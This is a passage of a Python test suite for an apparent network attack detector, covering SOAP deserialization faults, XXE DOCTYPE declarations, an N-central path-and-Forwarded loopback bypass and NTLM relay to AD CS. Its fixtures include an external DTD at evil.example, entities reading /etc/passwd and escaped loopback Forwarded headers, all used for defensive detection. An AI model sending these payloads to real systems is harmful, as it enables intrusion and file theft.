    """CDATA and character references reach the class name; entities do not."""
    S = hw.soap_fault_exception_names
    h = S(_sx_env11(_sx_fault(
        '<detail><exceptionName><![CDATA[a.B.Cdata]]></exceptionName>'
        '</detail>')))
    check("097 text: CDATA content becomes the class name",
          h and h[0].class_name == "a.B.Cdata")
    h = S(_sx_env11(_sx_fault(
        '<detail><exceptionName>a&#46;B&#x2E;C</exceptionName></detail>')))
    check("097 text: numeric character references resolve",
          h and h[0].class_name == "a.B.C")
    h = S(_sx_env11(_sx_fault(
        '<detail><exceptionName>a&amp;B</exceptionName></detail>')))
    check("097 text: the five predefined entities resolve",
          h and h[0].class_name == "a&B")
    h = S(_sx_env11(_sx_fault(
        '<detail><exceptionName>&xxe;</exceptionName></detail>')))
    check("097 text: a general entity reference is NEVER expanded",
          h and h[0].class_name == "&xxe;")
    h = S(_sx_env11(_sx_fault(
        '<detail><exceptionName>  a.B  </exceptionName></detail>')))
    check("097 text: surrounding whitespace is kept, as Axis does not trim",
          h and h[0].class_name == "  a.B  ")


def test_097_fires_and_reports():
    f = _f(_sx_req(_sx_env11(_sx_fault())), "HTTP-097")
    check("097: a SOAP 1.1 inbound fault is critical",
          f is not None and f.severity == "critical")
    check("097: the SOAP version is reported",
          f is not None and f.evidence["soap_version"] == "1.1")
    check("097: the endpoint path is reported",
          f is not None
          and f.evidence["endpoint_path"] == "/dms/services/ServerUI")
    check("097: the class name is carried as evidence",
          f is not None and f.evidence["class_name"] == _GADGET)
    check("097: no gadget list is consulted - any class name fires",
          _f(_sx_req(_sx_env11(_sx_fault(cls="com.example.Harmless"))),
             "HTTP-097") is not None)
    check("097: application/soap+xml is identified too",
          _f(_sx_req(_sx_env11(_sx_fault()),
                     ctype=b"application/soap+xml"), "HTTP-097") is not None)
    check("097: the rule does not gate on path",
          _f(_sx_req(_sx_env11(_sx_fault()), target=b"/axis/services/Foo"),
             "HTTP-097") is not None)
    # Several faults in one body: the locator finds each one, and the
    # attack-class dedup then collapses them to one finding per
    # (code, client, server:port), which is the module-wide behaviour and
    # applies to the new codes too.
    two = _sx_env11(_sx_fault(cls="a.A") + _sx_fault(cls="b.B"))
    check("097: the locator enumerates every qualifying exceptionName",
          [h.class_name for h in hw.soap_fault_exception_names(two)]
          == ["a.A", "b.B"])
    w = hw.HttpWatch()
    out = w.feed("x", "10.0.0.5", "10.0.0.9", 80, _sx_req(two), True, now=1.0)
    check("097: attack-class dedup collapses them to one finding",
          len([x for x in out if x.code == "HTTP-097"]) == 1)
    check("097: and records the suppression",
          w.stats.get("attacks_suppressed", 0) >= 1)


def test_097_encodings():
    body = _sx_env11(_sx_fault())
    check("097 encoding: UTF-16LE with a BOM is decoded",
          _f(_sx_req(("﻿" + body).encode("utf-16-le")),
             "HTTP-097") is not None)
    check("097 encoding: UTF-16BE with a BOM is decoded",
          _f(_sx_req(("﻿" + body).encode("utf-16-be")),
             "HTTP-097") is not None)
    check("097 encoding: UTF-8 with a BOM is decoded",
          _f(_sx_req(("﻿" + body).encode("utf-8")),
             "HTTP-097") is not None)
    check("097 encoding: UTF-32LE with a BOM is decoded",
          _f(_sx_req(("﻿" + body).encode("utf-32-le")),
             "HTTP-097") is not None)
    check("097 encoding: BOM-less UTF-16LE is detected from the byte pattern",
          _f(_sx_req(body.encode("utf-16-le")), "HTTP-097") is not None)
    decl = '<?xml version="1.0" encoding="ISO-8859-1"?>'
    check("097 encoding: the XML declaration's encoding is honoured",
          _f(_sx_req(_sx_env11(_sx_fault(), decl=decl).encode("latin-1")),
             "HTTP-097") is not None)
    E = hw.xml_detect_encoding
    check("097 encoding: a UTF-8 BOM is reported with its length",
          E(b"\xef\xbb\xbf<x/>")[2] == 3)
    check("097 encoding: UTF-32LE is tested before UTF-16LE",
          E(b"\xff\xfe\x00\x00<")[0] == "utf-32-le")
    check("097 encoding: an unknown charset label falls back to utf-8",
          E(b"<x/>", b"no-such-charset")[0] == "utf-8")


def test_097_negatives():
    check("097 negative: a normal SOAP request is silent",
          _f(_sx_req(_sx_env11(
              '<ns:getServerInfo xmlns:ns="urn:x"><id>7</id>'
              '</ns:getServerInfo>')), "HTTP-097") is None)
    check("097 negative: a request Fault with no exceptionName is silent",
          _f(_sx_req(_sx_env11(_sx_fault(
              '<detail><stackTrace>x</stackTrace></detail>'))),
             "HTTP-097") is None)
    check("097 negative: a Fault with no detail at all is silent",
          _f(_sx_req(_sx_env11(
              '<s:Fault><faultcode>a</faultcode><faultstring>b</faultstring>'
              '</s:Fault>')), "HTTP-097") is None)
    check("097 negative: the word exceptionName as text is silent",
          _f(_sx_req(_sx_env11(
              '<ns:echo xmlns:ns="urn:x"><a>exceptionName org.evil.X</a>'
              '</ns:echo>')), "HTTP-097") is None)
    check("097 negative: a non-SOAP content type is silent",
          _f(_sx_req(_sx_env11(_sx_fault()), ctype=b"application/json"),
             "HTTP-097") is None)
    check("097 negative: a non-SOAP XML body is silent",
          _f(_sx_req("<root><Fault><detail><exceptionName>a.B"
                     "</exceptionName></detail></Fault></root>"),
             "HTTP-097") is None)
    check("097 negative: an empty body is silent",
          _f(_sx_req(""), "HTTP-097") is None)


def test_097_request_direction_only():
    """A Fault with an exceptionName in a RESPONSE is normal Axis output."""
    body = _sx_env11(_sx_fault()).encode()
    resp = (b"HTTP/1.1 500 Internal Server Error\r\n"
            b"Content-Type: text/xml\r\nContent-Length: "
            + str(len(body)).encode() + b"\r\n\r\n" + body)
    out = hw.HttpWatch().feed("x", "10.0.0.9", "10.0.0.5", 80, resp,
                              False, now=1.0)
    check("097 direction: a response fault does not fire",
          "HTTP-097" not in codes(out))
    check("097 direction: nor does the response raise 098",
          "HTTP-098" not in codes(out))


def test_097_inner_direction_guard():
    """check_soap_axis must refuse a response on its own, not only via
    dispatch.

    The bite tier escaped a mutation that deleted the function's own
    msg.kind test, because inspect_message only reaches it inside an
    "if msg.kind == 'request'" branch - so the outer gate hid the inner
    one. Both are load-bearing: the inner guard is what makes the function
    safe to call directly, which the h2c leg and any future caller do.
    """
    body = _sx_env11(_sx_fault()).encode()
    raw = (b"HTTP/1.1 500 Internal Server Error\r\n"
           b"Content-Type: text/xml\r\nContent-Length: "
           + str(len(body)).encode() + b"\r\n\r\n" + body)
    resp = hw.parse_message(raw, "response")
    check("097 inner guard: a response parses as a response",
          resp is not None and resp.kind == "response")
    if resp is None:
        return
    out = hw.check_soap_axis(resp, body)
    check("097 inner guard: called directly with a response it returns "
          "nothing", out == [])
    # and the same bytes as a request DO fire, so the guard is the only
    # thing making the difference
    req_raw = (b"POST /dms/services/ServerUI HTTP/1.1\r\nHost: v\r\n"
               b"Content-Type: text/xml\r\nContent-Length: "
               + str(len(body)).encode() + b"\r\n\r\n" + body)
    req = hw.parse_message(req_raw, "request")
    check("097 inner guard: the same body as a request fires",
          req is not None
          and [f.code for f in hw.check_soap_axis(req, body)] == ["HTTP-097"])


def test_098_doctype_in_a_soap_envelope():
    def dt(prolog, inner='<ns:p xmlns:ns="urn:x"/>'):
        return _sx_req(prolog + _sx_env11(inner, decl=""))
    f = _f(dt('<!DOCTYPE s:Envelope SYSTEM "http://evil.example:8080/e.dtd">'),
           "HTTP-098")
    check("098: an external SYSTEM DTD is critical",
          f is not None and f.severity == "critical")
    check("098: the external kind is reported",
          f is not None and f.evidence["external_kind"] == "SYSTEM")
    check("098: the scheme is reported",
          f is not None and f.evidence["external_scheme"] == "http")
    check("098: the host is reported, and never fetched",
          f is not None
          and f.evidence["external_host"] == "evil.example:8080")
    f = _f(dt('<!DOCTYPE s:Envelope PUBLIC "-//X//DTD X//EN" '
              '"ftp://h.example/a.dtd">'), "HTTP-098")
    check("098: a PUBLIC identifier is critical",
          f is not None and f.severity == "critical")
    check("098: the public id is reported",
          f is not None and f.evidence["public_id"] == "-//X//DTD X//EN")
    check("098: the PUBLIC form's system id is the second literal",
          f is not None and f.evidence["external_scheme"] == "ftp")
    f = _f(dt('<!DOCTYPE s:Envelope [<!ENTITY % p SYSTEM '
              '"http://e.example/x">%p;]>'), "HTTP-098")
    check("098: a parameter entity is critical",
          f is not None and f.severity == "critical"
          and f.evidence["declares_parameter_entity"] is True)
    f = _f(dt('<!DOCTYPE s:Envelope [<!ENTITY x SYSTEM "file:///etc/passwd">]>'),
           "HTTP-098")
    check("098: an external general entity is critical",
          f is not None and f.severity == "critical"
          and f.evidence["declares_external_entity"] is True)
    f = _f(dt('<!DOCTYPE s:Envelope [<!ELEMENT x ANY>]>'), "HTTP-098")
    check("098: element declarations alone are high, not critical",
          f is not None and f.severity == "high"
          and f.evidence["declares_element_or_attlist"] is True)
    check("098: a high finding reports no external identifier",
          f is not None and f.evidence["external_kind"] is None)
    f = _f(dt('<!DOCTYPE s:Envelope [<!ENTITY a "b">]>'), "HTTP-098")
    check("098: an internal entity with no retrieval is high",
          f is not None and f.severity == "high"
          and f.evidence["declares_entity"] is True
          and f.evidence["declares_external_entity"] is False)


def test_098_escaped_and_quoted_doctypes_are_content():
    check("098: an escaped &lt;!DOCTYPE in a string parameter is content",
          _f(_sx_req(_sx_env11(
              '<ns:echo xmlns:ns="urn:x"><a>&lt;!DOCTYPE foo SYSTEM '
              '"http://e/x"&gt;</a></ns:echo>')), "HTTP-098") is None)
    check("098: a DOCTYPE inside a comment is not a DOCTYPE",
          _f(_sx_req('<!-- <!DOCTYPE x SYSTEM "http://e/y"> -->'
                     + _sx_env11('<ns:p xmlns:ns="urn:x"/>', decl="")),
             "HTTP-098") is None)
    check("098: a DOCTYPE inside CDATA is not a DOCTYPE",
          _f(_sx_req(_sx_env11(
              '<ns:echo xmlns:ns="urn:x"><a><![CDATA[<!DOCTYPE z SYSTEM '
              '"http://e/z">]]></a></ns:echo>')), "HTTP-098") is None)
    # The bite tier found this gap: disabling comment skipping is INERT for
    # a plain "<!-- <!DOCTYPE ... > -->", because the generic "<!" branch
    # then skips to the declaration's own '>' and the scanner resumes past
    # it either way. It stops being inert when the comment contains a '>'
    # BEFORE the DOCTYPE-looking text, which is the shape that distinguishes
    # skipping a comment from skipping to the next '>'.
    check("098: a comment carrying '>' before DOCTYPE text is still a "
          "comment",
          _f(_sx_req('<!-- > <!DOCTYPE s:Envelope SYSTEM "http://evil/x" -->'
                     + _sx_env11('<ns:p xmlns:ns="urn:x"/>', decl="")),
             "HTTP-098") is None)
    check("098: the same shape inside a processing instruction is content",
          _f(_sx_req('<?pi > <!DOCTYPE s:Envelope SYSTEM "http://evil/x" ?>'
                     + _sx_env11('<ns:p xmlns:ns="urn:x"/>', decl="")),
             "HTTP-098") is None)
    check("098: and the same shape inside CDATA is content",
          _f(_sx_req(_sx_env11(
              '<ns:echo xmlns:ns="urn:x"><a><![CDATA[ > <!DOCTYPE z SYSTEM '
              '"http://e/z"]]></a></ns:echo>')), "HTTP-098") is None)
    check("098: a DOCTYPE after the root element is not in the prolog",
          _f(_sx_req(_sx_env11('<ns:p xmlns:ns="urn:x"/>')
                     + '<!DOCTYPE late SYSTEM "http://e/l">'),
             "HTTP-098") is None)
    check("098: a non-SOAP XML POST with a DOCTYPE is silent",
          _f(_sx_req('<!DOCTYPE foo SYSTEM "http://e/x"><foo><bar/></foo>'),
             "HTTP-098") is None)
    check("098: a clean SOAP request is silent",
          _f(_sx_req(_sx_env11('<ns:p xmlns:ns="urn:x"/>')),
             "HTTP-098") is None)


def test_098_parser_never_resolves_anything():
    """The scanner has no retrieval and no general-entity expansion.

    This is asserted on the text level rather than by watching for traffic,
    which the sealed-lab tier does separately: a scanner that cannot name a
    fetch cannot make one.
    """
    body = ('<!DOCTYPE s:Envelope [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            + _sx_env11('<ns:echo xmlns:ns="urn:x"><a>&xxe;</a></ns:echo>',
                        decl=""))
    f = _f(_sx_req(body), "HTTP-098")
    check("098 passive: the declaration is recorded",
          f is not None and f.evidence["declares_external_entity"] is True)
    check("098 passive: the system id is reported by scheme, not content",
          f is not None and f.evidence["external_scheme"] is None)
    text, _ = hw.xml_decode_body(body.encode())
    check("098 passive: the entity reference survives unexpanded",
          "&xxe;" in text)
    check("098 passive: no file content can appear in the scanned text",
          "root:" not in text)
    check("098 passive: xml_text_value leaves a general entity alone",
          hw.xml_text_value("&xxe;") == "&xxe;")
    check("098 passive: and resolves only character references",
          hw.xml_text_value("&#65;&amp;&xxe;") == "A&&xxe;")


# ---------------------------------------------------------------------------
# HTTP-099: N-central semicolon + Forwarded bypass
# ---------------------------------------------------------------------------
def _nc_req(target, *hdrs, method=b"GET"):
    h = b"".join(x + b"\r\n" for x in hdrs)
    return method + b" " + target + b" HTTP/1.1\r\nHost: nc.corp\r\n" + h + b"\r\n"


_ESC4 = b'Forwarded: for="12\\7.0.0.1"'
_ESC6 = b'Forwarded: for="[::\\1]"'


def test_099_path_half():
    T = hw.target_first_segment_param
    check("099 path: a raw ';' on the first segment is a path parameter",
          T(b"/dms;x=1/services/ServerUI") == (b"dms", b"x=1"))
    check("099 path: a bare ';' counts",
          T(b"/dms;/services/ServerUI") == (b"dms", b""))
    check("099 path: a clean path has none",
          T(b"/dms/services/ServerUI") is None)
    check("099 path: a parameter on a later segment is not the first",
          T(b"/dms/services;x=1/ServerUI") is None)
    check("099 path: jsessionid on the last segment is not the first",
          T(b"/dms/services/ServerUI;jsessionid=ABC") is None)
    # measured: %3B decodes to a literal ';' INSIDE the segment, so the
    # prefix no longer matches and the request reaches nothing
    check("099 path: %3B is not a path parameter",
          T(b"/dms%3Bx=1/services/ServerUI") is None)
    check("099 path: the query string is not searched",
          T(b"/dms/services/ServerUI?a=b;c=d") is None)
    check("099 path: a fragment is not searched",
          T(b"/dms/services/ServerUI#a;b") is None)
    check("099 path: a parameter on a single-segment path is found",
          T(b"/dms;x=1") == (b"dms", b"x=1"))


def test_099_forwarded_half():
    Q = hw.forwarded_escaped_quoted
    check("099 header: a quoted value with an embedded escape resolves",
          Q(b'"12\\7.0.0.1"') == b"127.0.0.1")
    check("099 header: a leading escape resolves",
          Q(b'"\\127.0.0.1"') == b"127.0.0.1")
    check("099 header: a mid-value escape resolves",
          Q(b'"127.0\\.0.1"') == b"127.0.0.1")
    check("099 header: a bracketed IPv6 escape resolves",
          Q(b'"[::\\1]"') == b"[::1]")
    # the legitimate look-alikes
    check("099 header: a quoted IPv6 node with no escape is None",
          Q(b'"[2001:db8::1]:4711"') is None)
    check("099 header: a quoted IPv4 with no escape is None",
          Q(b'"1.2.3.4"') is None)
    check("099 header: an unquoted value is None", Q(b"1.2.3.4") is None)
    check("099 header: an unquoted value with a backslash is None",
          Q(b"12\\7.0.0.1") is None)
    check("099 header: the obfuscated identifier form is None",
          Q(b'"_hidden"') is None)
    check("099 header: a bare pair of quotes is None", Q(b'""') is None)


def test_099_forwarded_node_enumeration():
    F = hw.forwarded_for_nodes
    check("099 nodes: one header, one element",
          F([b'for=1.2.3.4']) == [(0, 0, b"1.2.3.4")])
    check("099 nodes: comma-separated elements are each read",
          F([b'for=1.2.3.4, for=5.6.7.8'])
          == [(0, 0, b"1.2.3.4"), (0, 1, b"5.6.7.8")])
    check("099 nodes: several header instances are each read",
          F([b'for=1.2.3.4', b'for=5.6.7.8'])
          == [(0, 0, b"1.2.3.4"), (1, 0, b"5.6.7.8")])
    check("099 nodes: the parameter name folds case",
          F([b'FOR=1.2.3.4']) == [(0, 0, b"1.2.3.4")])
    check("099 nodes: other parameters in the element are skipped",
          F([b'proto=https;for="1.2.3.4";host=x'])
          == [(0, 0, b'"1.2.3.4"')])
    check("099 nodes: a comma inside a quoted value does not split it",
          F([b'for="a,b"']) == [(0, 0, b'"a,b"')])
    check("099 nodes: a semicolon inside a quoted value does not split it",
          F([b'for="a;b"']) == [(0, 0, b'"a;b"')])
    check("099 nodes: an escaped quote does not end the string",
          F([b'for="a\\"b"']) == [(0, 0, b'"a\\"b"')])
    check("099 nodes: the raw value keeps its quotes and backslashes",
          F([b'for="12\\7.0.0.1"']) == [(0, 0, b'"12\\7.0.0.1"')])
    check("099 nodes: a 'by' parameter is not a 'for'",
          F([b'by="12\\7.0.0.1"']) == [])


def test_099_fires_on_both_halves_only():
    def hit(raw):
        return _f(raw, "HTTP-099")
    f = hit(_nc_req(b"/dms;x=1/services/ServerUI", _ESC4))
    check("099: both halves present is critical",
          f is not None and f.severity == "critical")
    check("099: the path segment is reported",
          f is not None and f.evidence["path_segment"] == "dms")
    check("099: the path parameter is reported",
          f is not None and f.evidence["path_parameter"] == "x=1")
    check("099: the raw for value is reported",
          f is not None and f.evidence["for_raw"] == '"12\\7.0.0.1"')
    check("099: the resolved address is reported",
          f is not None and f.evidence["for_resolved"] == "127.0.0.1")
    check("099: a loopback resolution is flagged",
          f is not None and f.evidence["resolves_to_loopback"] is True)
    f = hit(_nc_req(b"/dms;x=1/services/ServerUI", _ESC6))
    check("099: the bracketed IPv6 loopback form fires",
          f is not None and f.evidence["for_resolved"] == "[::1]"
          and f.evidence["resolves_to_loopback"] is True)
    check("099: a bare ';' on the dms segment fires",
          hit(_nc_req(b"/dms;/services/ServerUI", _ESC4)) is not None)
    check("099: the header name folds case",
          hit(_nc_req(b"/dms;x=1/services/ServerUI",
                      b'forwarded: for="12\\7.0.0.1"')) is not None)
    check("099: an upper-case header name folds too",
          hit(_nc_req(b"/dms;x=1/services/ServerUI",
                      b'FORWARDED: for="12\\7.0.0.1"')) is not None)
    check("099: a non-loopback escape still fires, and is flagged as such",
          (lambda g: g is not None
           and g.evidence["resolves_to_loopback"] is False)(
              hit(_nc_req(b"/dms;x=1/services/ServerUI",
                          b'Forwarded: for="10.\\1.1.1"'))))
    # neither half alone
    check("099: the path half alone is silent",
          hit(_nc_req(b"/dms;x=1/services/ServerUI")) is None)
    check("099: the path half with a normal Forwarded is silent",
          hit(_nc_req(b"/dms;x=1/services/ServerUI",
                      b"Forwarded: for=192.0.2.9")) is None)
    check("099: the header half alone is silent",
          hit(_nc_req(b"/dms/services/ServerUI", _ESC4)) is None)
    check("099: a normal request is silent",
          hit(_nc_req(b"/dms/services/ServerUI")) is None)


def test_099_position_is_reported_not_required():
    """Jetty honours the FIRST element; every position is still scanned."""
    f = _f(_nc_req(b"/dms;x=1/services/ServerUI", _ESC4), "HTTP-099")
    check("099 position: a first-element hit is marked honoured",
          f is not None and f.evidence["honoured_by_jetty"] is True
          and f.evidence["forwarded_instance"] == 0
          and f.evidence["forwarded_element"] == 0)
    f = _f(_nc_req(b"/dms;x=1/services/ServerUI",
                   b"Forwarded: for=1.2.3.4", _ESC4), "HTTP-099")
    check("099 position: a second header instance still fires",
          f is not None and f.evidence["forwarded_instance"] == 1)
    check("099 position: and is marked as one Jetty would not have honoured",
          f is not None and f.evidence["honoured_by_jetty"] is False)
    f = _f(_nc_req(b"/dms;x=1/services/ServerUI",
                   b'Forwarded: for=1.2.3.4, for="12\\7.0.0.1"'), "HTTP-099")
    check("099 position: a second element in one header still fires",
          f is not None and f.evidence["forwarded_element"] == 1
          and f.evidence["honoured_by_jetty"] is False)


def test_099_measured_exclusions():
    def hit(raw):
        return _f(raw, "HTTP-099")
    check("099 exclusion: %3B is not matched, measured as unreachable",
          hit(_nc_req(b"/dms%3Bx=1/services/ServerUI", _ESC4)) is None)
    check("099 exclusion: X-Forwarded-For is not unescaped, so it is out",
          hit(_nc_req(b"/dms;x=1/services/ServerUI",
                      b'X-Forwarded-For: "12\\7.0.0.1"')) is None)
    check("099 exclusion: a legitimate quoted IPv6 node does not fire",
          hit(_nc_req(b"/dms;x=1/services/ServerUI",
                      b'Forwarded: for="[2001:db8::1]:4711"')) is None)
    check("099 exclusion: for=unknown does not fire",
          hit(_nc_req(b"/dms;x=1/services/ServerUI",
                      b"Forwarded: for=unknown")) is None)
    check("099 exclusion: an obfuscated identifier does not fire",
          hit(_nc_req(b"/dms;x=1/services/ServerUI",
                      b'Forwarded: for="_hidden"')) is None)
    check("099 exclusion: a parameter on a different first segment is out",
          hit(_nc_req(b"/api;x=1/services/ServerUI", _ESC4)) is None)
    check("099 exclusion: ;jsessionid= alone does not fire",
          hit(_nc_req(b"/dms/services/ServerUI;jsessionid=ABC",
                      _ESC4)) is None)


def test_099_loopback_recognition():
    L = hw._is_loopback_node
    for good in (b"127.0.0.1", b"127.1.2.3", b"127.0.0.1:8080",
                 b"[::1]", b"[0:0:0:0:0:0:0:1]"):
        check(f"099 loopback: {good.decode()} is loopback", L(good))
    for bad in (b"10.1.1.1", b"192.0.2.9", b"[2001:db8::1]", b"[::2]",
                b"unknown", b"_hidden", b"", b"[::1", b"128.0.0.1"):
        check(f"099 loopback: {bad.decode()!r} is not loopback", not L(bad))


def test_099_h2c_parity():
    """HTTP-099 rides :path plus headers, so it gets real h2c coverage."""
    def h2(target, fwd=()):
        st = hw.H2ConnectionState("h2nc", synced=True)
        blk = (_hpack_literal(b":method", b"GET")
               + _hpack_literal(b":scheme", b"http")
               + _hpack_literal(b":authority", b"nc.corp")
               + _hpack_literal(b":path", target))
        for v in fwd:
            blk += _hpack_literal(b"forwarded", v)
        return st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                   hw.FLAG_END_HEADERS, 1, blk)],
                       from_client=True, now=1.0)
    out = h2(b"/dms;x=1/services/ServerUI", [b'for="12\\7.0.0.1"'])
    check("099 h2c: fires over a decoded header block",
          "HTTP-099" in codes(out))
    hit = [f for f in out if f.code == "HTTP-099"]
    check("099 h2c: the transport is recorded",
          hit and hit[0].evidence["transport"] == "h2c")
    check("099 h2c: the IPv6 form fires too",
          "HTTP-099" in codes(h2(b"/dms;x=1/services/ServerUI",
                                 [b'for="[::\\1]"'])))
    check("099 h2c: a clean path is silent",
          "HTTP-099" not in codes(h2(b"/dms/services/ServerUI",
                                     [b'for="12\\7.0.0.1"'])))
    check("099 h2c: no Forwarded is silent",
          "HTTP-099" not in codes(h2(b"/dms;x=1/services/ServerUI")))
    check("099 h2c: a legitimate quoted IPv6 node is silent",
          "HTTP-099" not in codes(h2(b"/dms;x=1/services/ServerUI",
                                     [b'for="[2001:db8::1]:4711"'])))


# ---------------------------------------------------------------------------
# HTTP-100 / HTTP-101 / HTTP-102: AD CS Web Enrollment over NTLM (ESC8)
# ---------------------------------------------------------------------------

def _ntlm_type3(user="DC01$", domain="CORP", host="WS1",
                nt=b"\xAA" * 24, lm=b"", unicode_flag=True,
                with_mic=False, trunc=None):
    """Build an MS-NLMP 2.2.1.3 AUTHENTICATE_MESSAGE.

    Built here rather than pasted as a constant so the encoding, the
    security-buffer offsets and the flag can each be varied independently -
    a fixture that can only produce one shape cannot test a parser whose
    whole risk is in the other shapes.
    """
    import struct
    enc = ((lambda x: x.encode("utf-16-le")) if unicode_flag
           else (lambda x: x.encode("latin-1")))
    du, uu, wu = enc(domain), enc(user), enc(host)
    base = 72 + (16 if with_mic else 0)
    off = base
    parts = []

    def sb(data):
        nonlocal off
        s = struct.pack("<HHI", len(data), len(data), off)
        off += len(data)
        parts.append(data)
        return s

    lm_sb, nt_sb = sb(lm), sb(nt)
    d_sb, u_sb, w_sb, k_sb = sb(du), sb(uu), sb(wu), sb(b"")
    flags = 0x00000001 if unicode_flag else 0x00000002
    blob = (b"NTLMSSP\x00" + struct.pack("<I", 3) + lm_sb + nt_sb + d_sb
            + u_sb + w_sb + k_sb + struct.pack("<I", flags) + b"\x00" * 8
            + (b"\x11" * 16 if with_mic else b"") + b"".join(parts))
    return blob[:trunc] if trunc is not None else blob


def _ntlm_type1(domain="CORP", host="WS1", flags=0x00000002):
    import struct
    du, wu = domain.encode("latin-1"), host.encode("latin-1")
    off = 32
    parts = []

    def sb(data):
        nonlocal off
        s = struct.pack("<HHI", len(data), len(data), off)
        off += len(data)
        parts.append(data)
        return s

    d_sb, w_sb = sb(du), sb(wu)
    return (b"NTLMSSP\x00" + struct.pack("<I", 1)
            + struct.pack("<I", flags) + d_sb + w_sb + b"".join(parts))


def _ntlm_type2(target="CORP"):
    import struct
    tu = target.encode("utf-16-le")
    # The fixed part is 56 bytes with the Version field present: signature 8,
    # type 4, TargetNameFields 8, flags 4, ServerChallenge 8, Reserved 8,
    # TargetInfoFields 8, Version 8. The payload therefore starts at 56, not
    # 48 - declaring 48 points the buffer into Version, which the parser will
    # faithfully decode as NULs rather than guessing what was meant.
    t_sb = struct.pack("<HHI", len(tu), len(tu), 56)
    return (b"NTLMSSP\x00" + struct.pack("<I", 2) + t_sb
            + struct.pack("<I", 0x00000001) + b"\x01" * 8 + b"\x00" * 8
            + struct.pack("<HHI", 0, 0, 56 + len(tu)) + b"\x00" * 8 + tu)


def _auth(blob, scheme=b"NTLM"):
    import base64
    return scheme + b" " + base64.b64encode(blob)


def _adcs_body(template="DomainController", csr=True, mode="newreq",
               extra_attrs=(), sep="\n", attr_name="CertificateTemplate"):
    import urllib.parse
    attrs = ([f"{attr_name}:{template}"] if template is not None else [])
    attrs.extend(extra_attrs)
    fields = {"Mode": mode, "CertAttrib": sep.join(attrs),
              "TargetStoreFlags": "0", "SaveCert": "yes", "ThumbPrint": ""}
    if csr:
        fields["CertRequest"] = (
            "-----BEGIN CERTIFICATE REQUEST-----\nMIIBde\n"
            "-----END CERTIFICATE REQUEST-----\n")
    return urllib.parse.urlencode(fields).encode()


URLENC = b"application/x-www-form-urlencoded"


def _esc8(path=b"/certsrv/certfnsh.asp", method=b"POST", auth=None,
          body=None, ctype=URLENC, cfg=None, visible=True, stats=None,
          transport="http/1.1"):
    return hw.check_adcs_esc8_fields(
        path, method,
        [_auth(_ntlm_type3())] if auth is None else auth,
        body=_adcs_body() if body is None else body,
        body_ctype=ctype, body_visible=visible, host=b"ca01.corp.local",
        cfg=cfg or hw.WATCH_DEFAULTS, stats=stats, transport=transport)


def test_ntlmssp_parser():
    # --- the three message types round-trip ---
    t1 = hw.parse_ntlmssp(_ntlm_type1())
    check("ntlmssp: Type 1 recognised", t1 and t1["message_type"] == 1)
    check("ntlmssp: Type 1 OEM domain decoded", t1["domain"] == "CORP")
    t2 = hw.parse_ntlmssp(_ntlm_type2())
    check("ntlmssp: Type 2 recognised", t2 and t2["message_type"] == 2)
    check("ntlmssp: Type 2 unicode target decoded", t2["target_name"] == "CORP")
    t3 = hw.parse_ntlmssp(_ntlm_type3())
    check("ntlmssp: Type 3 recognised", t3 and t3["message_type"] == 3)
    check("ntlmssp: Type 3 unicode user decoded", t3["username"] == "DC01$")
    check("ntlmssp: Type 3 domain decoded", t3["domain"] == "CORP")
    check("ntlmssp: Type 3 workstation decoded", t3["workstation"] == "WS1")
    check("ntlmssp: Type 3 NT response length recorded",
          t3["nt_response_length"] == 24)
    check("ntlmssp: Type 3 is not anonymous", t3["anonymous"] is False)

    # --- the UNICODE flag, not a guess, decides the encoding ---
    oem = hw.parse_ntlmssp(_ntlm_type3(unicode_flag=False))
    check("ntlmssp: the OEM flag selects a single-byte decode",
          oem["username"] == "DC01$" and oem["domain"] == "CORP")
    # A UTF-16LE name read as OEM would carry interleaved NULs. That is the
    # exact bug a flag-ignoring parser produces, so it is asserted against.
    check("ntlmssp: unicode names carry no NUL padding",
          "\x00" not in (t3["username"] or ""))

    # --- the MIC shifts every payload offset by 16 bytes ---
    mic = hw.parse_ntlmssp(_ntlm_type3(with_mic=True))
    check("ntlmssp: a MIC-bearing Type 3 still decodes its names",
          mic["username"] == "DC01$" and mic["domain"] == "CORP")

    # --- anonymous: no NT and no LM response ---
    anon = hw.parse_ntlmssp(_ntlm_type3(nt=b"", lm=b""))
    check("ntlmssp: a null session is marked anonymous",
          anon["anonymous"] is True)
    check("ntlmssp: an LM-only response is not anonymous",
          hw.parse_ntlmssp(_ntlm_type3(nt=b"", lm=b"\x01" * 24))["anonymous"]
          is False)

    # --- 2.2.1.1: a NEGOTIATE's names are ALWAYS OEM ---
    # A real Windows client sets NTLMSSP_NEGOTIATE_UNICODE in its Type 1 to
    # advertise what it can do, and still sends OEM bytes in these two
    # fields. A parser that consults the flag here turns "CORP" into
    # mojibake; that was a real defect, found by the impacket xcheck oracle
    # after this fixture's cleared flag and the conformance vector's
    # zero-length DomainName both failed to expose it. Pinned locally so
    # the regression is caught with or without impacket installed.
    uni_t1 = hw.parse_ntlmssp(_ntlm_type1(flags=0x00088207))
    check("ntlmssp: a Type 1 with UNICODE set still decodes OEM names",
          uni_t1["domain"] == "CORP" and uni_t1["workstation"] == "WS1")
    check("ntlmssp: and the flag itself is still reported",
          uni_t1["negotiate_flags"] == 0x00088207)
    check("ntlmssp: a Type 1 with the flag clear decodes the same way",
          hw.parse_ntlmssp(_ntlm_type1())["domain"] == "CORP")

    # --- rejection ---
    check("ntlmssp: a foreign blob is rejected",
          hw.parse_ntlmssp(b"NOTNTLM\x00" + b"\x01\x00\x00\x00") is None)
    check("ntlmssp: an unknown message type is rejected",
          hw.parse_ntlmssp(b"NTLMSSP\x00" + (9).to_bytes(4, "little")) is None)
    check("ntlmssp: a blob shorter than the header is rejected",
          hw.parse_ntlmssp(b"NTLMSSP\x00") is None)
    check("ntlmssp: an empty blob is rejected",
          hw.parse_ntlmssp(b"") is None)

    # --- truncation yields the type and no invented fields ---
    short = hw.parse_ntlmssp(_ntlm_type3(trunc=40))
    check("ntlmssp: a truncated Type 3 still reports its type",
          short and short["message_type"] == 3)
    check("ntlmssp: a truncated Type 3 invents no username",
          short.get("username") is None)

    # --- a declared length past the end of the blob is dropped, not read ---
    import struct
    liar = bytearray(_ntlm_type3())
    struct.pack_into("<HHI", liar, 36, 4096, 4096, 64)   # UserName fields
    lied = hw.parse_ntlmssp(bytes(liar))
    check("ntlmssp: an out-of-range security buffer yields no string",
          lied is not None and lied.get("username") is None)
    check("ntlmssp: and the message is still reported",
          lied["message_type"] == 3)
    far = bytearray(_ntlm_type3())
    struct.pack_into("<HHI", far, 36, 8, 8, 0xFFFFFF00)
